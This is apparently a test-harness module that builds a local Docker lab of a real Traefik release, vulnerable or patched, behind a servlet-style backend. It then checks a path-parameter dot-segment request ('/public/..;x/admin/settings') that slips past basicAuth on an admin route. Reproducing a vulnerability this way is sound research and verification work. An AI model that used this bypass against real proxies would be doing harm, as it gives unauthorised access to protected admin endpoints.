// Reference lab for Traefik GHSA-cp28-5662-543f / CVE-2026-137481, on the REAL software.
// Traefik (official image, pinned by digest) routes /public with no middleware and /admin
// behind basicAuth; both go to ONE backend that strips path parameters like a servlet
// container. Vulnerable: traefik v3.7.17, where sanitizePath (on by default) leaves
// "/..;x/" unresolved, so /public/..;x/admin matches the public router and the backend
// resolves it to /admin. Patched: traefik v3.7.18 (the same config, the fixed release).
// Needs Docker. Containers are labelled grimoire-reference=1 and removed on close.
import { spawnSync } from 'node:child_process';
import { createHash, randomBytes } from 'node:crypto';
import { mkdtempSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { client } from './_kit.mjs';

export const meta = { playbook: 'traefik-sanitizepath-dot-segment-param-bypass', requires: ['docker'] };
const IMAGES = {
  vulnerable: 'traefik@sha256:f4bb143d1135a579b630ed491e17ec50f6f7c9c6a30585ff3d385471d2a86f5a', // v3.7.17
  patched: 'traefik@sha256:9c437ac4f09ce6f4980a8544902d3475fdf70a1a7c578729581d2535dfa7d635', // v3.7.18
  node: 'node@sha256:4e5e4d771c83a7427bf92fa7706b43a3bb0e0374ff2583319a4af2e46e05e694', // 22.23.5-alpine3.25
};

// the shared backend: strips ;params from every segment, then resolves dot segments (servlet-style)
const BACKEND = `
const http = require('node:http');
const norm = (raw) => { const out = []; for (const s of raw.split('?')[0].split('/').slice(1).map((s) => s.split(';')[0])) { if (s === '..') out.pop(); else if (s !== '.' && s !== '') out.push(s); } return '/' + out.join('/'); };
http.createServer((req, res) => {
  const p = norm(req.url);
  res.setHeader('content-type', 'application/json');
  if (p === '/public' || p.startsWith('/public/')) return res.end(JSON.stringify({ page: 'public status', path: p }));
  if (p === '/admin' || p.startsWith('/admin/')) return res.end(JSON.stringify({ admin: true, secrets: 'TRAEFIK-ADMIN-MARKER', path: p, received: req.url }));
  res.statusCode = 404; res.end(JSON.stringify({ error: 'not found', path: p }));
}).listen(8080);`;

const docker = (...args) => {
  const r = spawnSync('docker', args, { encoding: 'utf8', timeout: 120_000 });
  if (r.status !== 0) throw new Error(`docker ${args[0]}: ${(r.stderr || r.stdout).trim().slice(0, 300)}`);
  return r.stdout.trim();
};

export async function start({ patched }) {
  const id = `grimoire-ref-traefik-${randomBytes(4).toString('hex')}`;
  const password = randomBytes(12).toString('hex');
  const sha = createHash('sha1').update(password).digest('base64');
  const dynamic = [
    'http:',
    '  routers:',
    '    public:',
    '      rule: "PathPrefix(`/public`)"',
    '      entryPoints: [web]',
    '      service: app',
    '    admin:',
    '      rule: "PathPrefix(`/admin`)"',
    '      entryPoints: [web]',
    '      middlewares: [auth]',
    '      service: app',
    '  middlewares:',
    '    auth:',
    '      basicAuth:',
    `        users: ["ops:{SHA}${sha}"]`,
    '  services:',
    '    app:',
    '      loadBalancer:',
    '        servers:',
    '          - url: "http://app:8080"',
    '',
  ].join('\n');
  const dir = mkdtempSync(join(tmpdir(), 'grimoire-traefik-'));
  writeFileSync(join(dir, 'dynamic.yml'), dynamic);
  const cleanup = () => {
    spawnSync('docker', ['rm', '-f', `${id}-proxy`, `${id}-app`], { stdio: 'ignore' });
    spawnSync('docker', ['network', 'rm', id], { stdio: 'ignore' });
    rmSync(dir, { recursive: true, force: true });
  };
  try {
    docker('network', 'create', '--label', 'grimoire-reference=1', id);
    docker('run', '-d', '--name', `${id}-app`, '--network', id, '--network-alias', 'app', '--label', 'grimoire-reference=1', IMAGES.node, 'node', '-e', BACKEND);
    docker('create', '--name', `${id}-proxy`, '--network', id, '--label', 'grimoire-reference=1', '-p', '127.0.0.1::80',
      patched ? IMAGES.patched : IMAGES.vulnerable,
      '--entryPoints.web.address=:80', '--providers.file.filename=/dynamic.yml', '--log.level=ERROR');
    docker('cp', join(dir, 'dynamic.yml'), `${id}-proxy:/dynamic.yml`);
    docker('start', `${id}-proxy`);
    const port = docker('port', `${id}-proxy`, '80/tcp').split('\n')[0].split(':').pop();
    const url = `http://127.0.0.1:${port}`;
    const http = client(url);
    for (let i = 0; ; i++) {
      try {
        if ((await http('GET', '/public/status')).status === 200) break;
      } catch {}
      if (i > 100) throw new Error('lab did not become ready');
      await new Promise((r) => setTimeout(r, 200));
    }
    return { url, password, close: async () => cleanup() };
  } catch (e) {
    cleanup();
    throw e;
  }
}

export async function verify(base, lab) {
  const http = client(base);
  const auth = { authorization: `Basic ${Buffer.from(`ops:${lab.password}`).toString('base64')}` };
  const admin = await http('GET', '/admin/settings');
  const withCreds = await http('GET', '/admin/settings', { headers: auth });
  const dots = await http('GET', '/public/../admin/settings');
  const encoded = await http('GET', '/public/%2e%2e/admin/settings');
  const hit = await http('GET', '/public/..;x/admin/settings');
  return {
    control: admin.status === 401 && /realm="traefik"/i.test(admin.headers.get('www-authenticate') ?? '') && withCreds.status === 200 && dots.status === 401 && encoded.status === 401,
    controlEvidence: `/admin ${admin.status} (${admin.headers.get('www-authenticate')}), with creds ${withCreds.status}, /public/../admin ${dots.status}, %2e%2e ${encoded.status}`,
    ok: hit.status === 200 && hit.text.includes('TRAEFIK-ADMIN-MARKER'),
    evidence: `/public/..;x/admin/settings → ${hit.status}${hit.json?.received ? ` (backend received ${hit.json.received})` : ''}`,
    steps: ['fingerprint-traefik', 'map-protected-routers', 'baseline-control', 'dot-segment-params', 'verify'],
  };
}
